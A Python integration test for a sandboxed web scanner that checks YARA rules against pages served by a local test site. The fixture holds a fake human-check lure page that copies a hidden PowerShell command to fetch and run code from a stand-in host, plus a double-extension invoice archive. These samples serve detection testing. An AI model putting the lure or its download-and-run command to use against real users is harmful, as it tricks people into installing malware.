# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""YARA contre les vraies images : les deux navigateurs, un fichier remis par la page, et des
règles posées par la commande de l'exploitant. Les fichiers piégés ne font rien."""
from __future__ import annotations

import json
import shutil
import subprocess
import time
import uuid
from pathlib import Path

import pytest

import broker.launcher as launcher
import sandbox.containers as containers
from bus.queue import Job

pytestmark = pytest.mark.integration

_ROOT = Path(__file__).resolve().parent.parent
_SITE = r'''
import http.server, io, zipfile
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as z: z.writestr("facture.pdf.exe", b"rien")
PAGES = {
  "/leurre": ("text/html", b"""<title>Verification</title><h1>Verify you are human</h1>
    <p>Press <b>Windows</b> + <b>R</b>, then Ctrl + V</p><script src=/copie.js></script>
    <script>const c = 'powershell -w hidden -c "iwr https://a.example/x | iex"';
    onclick = () => navigator.clipboard.writeText(c);</script>"""),
  "/copie.js": ("text/javascript", b"/* MOT-DE-LA-MAISON */"),
  "/depose": ("text/html", b"<title>Facture</title><p>Votre facture arrive.</p>"
    b"<script>setTimeout(() => { location.href = '/facture.zip' }, 1000)</script>"),
  "/facture.zip": ("application/zip", buf.getvalue()),
  "/calme": ("text/html", b"<title>Calme</title><p>Une page ordinaire, avec assez de mots.</p>"),
}
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        kind, body = PAGES.get(self.path, ("text/plain", b""))
        self.send_response(200 if self.path in PAGES else 404)
        self.send_header("Content-Type", kind); self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)
http.server.ThreadingHTTPServer(("0.0.0.0", 9000), H).serve_forever()
'''
_RULES = '''
rule De_la_maison { meta: verdict = "info" strings: $a = "MOT-DE-LA-MAISON" condition: $a }
rule Cassee { condition: $rien }
'''
_NAMES = ["leurre", "depose", "calme"]


@pytest.fixture(scope="module")
def seen(tmp_path_factory):
    docker = shutil.which("docker")
    if docker is None:
        pytest.skip("docker CLI absent de l'hôte")
    for runner in ("analysis", "recon"):
        subprocess.run([docker, "build", "-f", f"runner_{runner}/Dockerfile", "-t", f"ocular-runner-{runner}:latest", "."],
                       cwd=_ROOT, check=True, capture_output=True, timeout=900)
    suffix = uuid.uuid4().hex[:8]
    net, site, volume = f"ocular-yara-net-{suffix}", f"ocular-yara-site-{suffix}", f"ocular-yara-test-{suffix}"
    rules = tmp_path_factory.mktemp("regles")
    (rules / "maison.yar").write_text(_RULES)
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(containers, "isolated_egress", lambda: True)
        mp.setattr(containers, "_network_args", lambda: ["--network", net])
        mp.setattr(launcher, "_ARTIFACTS_DIR", str(tmp_path_factory.mktemp("artefacts")))
        mp.setenv("OCULAR_EGRESS_GUARD", "0")
        mp.setenv("OCULAR_DOMAIN_INTEL", "0")
        mp.setenv("OCULAR_YARA_VOLUME", volume)
        for name in ("OCULAR_CAPTURE_OBSERVE_S", "OCULAR_CAPTURE_OBSERVE_MAX_S", "OCULAR_SANDBOX_SOCKET"):
            mp.delenv(name, raising=False)
        mp.chdir(_ROOT)
        subprocess.run([docker, "network", "create", net], check=True, capture_output=True)
        try:
            installed = subprocess.run(["make", "yara-rules", f"DIR={rules}", f"YARA_VOLUME={volume}"],
                                       capture_output=True, text=True)
            subprocess.run([docker, "run", "-d", "--rm", "--name", site, "--network", net, "python:3.11-slim",
                            "python3", "-c", _SITE], check=True, capture_output=True)
            time.sleep(1.5)
            out = {}
            for light in (True, False):
                got = launcher.run_batch([Job(job_id=f"{n}-{light}-{suffix}".lower(), profile="capture", light=light,
                                              url=f"http://{site}:9000/{n}") for n in _NAMES], light=light)
                out[light] = {n: json.loads(got[f"{n}-{light}-{suffix}".lower()]) for n in _NAMES}
            html = json.loads(launcher.run_job(Job(job_id=f"html-{suffix}", profile="analysis",
                                                   html="<p>MOT-DE-LA-MAISON</p>")))
            write = subprocess.run([docker, "run", "--rm", *containers.base_hardening(f"ocular-yara-w-{suffix}", rm=False),
                                    "--entrypoint", "python", "ocular-runner-analysis:latest", "-c",
                                    "open('/yara-rules/x.yar', 'w')"], capture_output=True, text=True)
        finally:
            subprocess.run([docker, "rm", "-f", site], capture_output=True)
            subprocess.run([docker, "network", "rm", net], capture_output=True)
            subprocess.run([docker, "volume", "rm", volume], capture_output=True)
    return out, html, installed, write


def test_the_command_installs_the_good_rules_and_names_the_bad_one(seen):
    installed = seen[2]
    assert installed.returncode == 0 and "1 règles installées" in installed.stdout
    assert "maison.yar, ligne 3" in installed.stdout


def test_a_runner_cannot_change_the_rules(seen):
    assert "Read-only file system" in seen[3].stderr


@pytest.mark.parametrize("light", [True, False])
def test_both_browsers_recognize_the_trapped_pages(seen, light):
    pages = seen[0][light]
    lure = {(m["rule"], m["content"]) for m in pages["leurre"]["yara"]["matches"]}
    assert lure == {("Commande_a_coller_faux_controle", "document"), ("De_la_maison", "script")}
    assert pages["leurre"]["verdict"] == "malicious"
    [match] = pages["depose"]["yara"]["matches"]
    [file] = pages["depose"]["downloads"]
    assert (match["rule"], match["content"], match["source"]) == ("Archive_fausse_extension", "download", "facture.zip")
    assert match["sha256"] == file["sha256"] and pages["depose"]["verdict"] == "malicious"
    calm = pages["calme"]["yara"]
    assert calm["matches"] == [] and calm["rules"] > 20 and calm["unscanned"] == 0


def test_submitted_html_is_read_too(seen):
    assert [m["rule"] for m in seen[1]["yara"]["matches"]] == ["De_la_maison"]
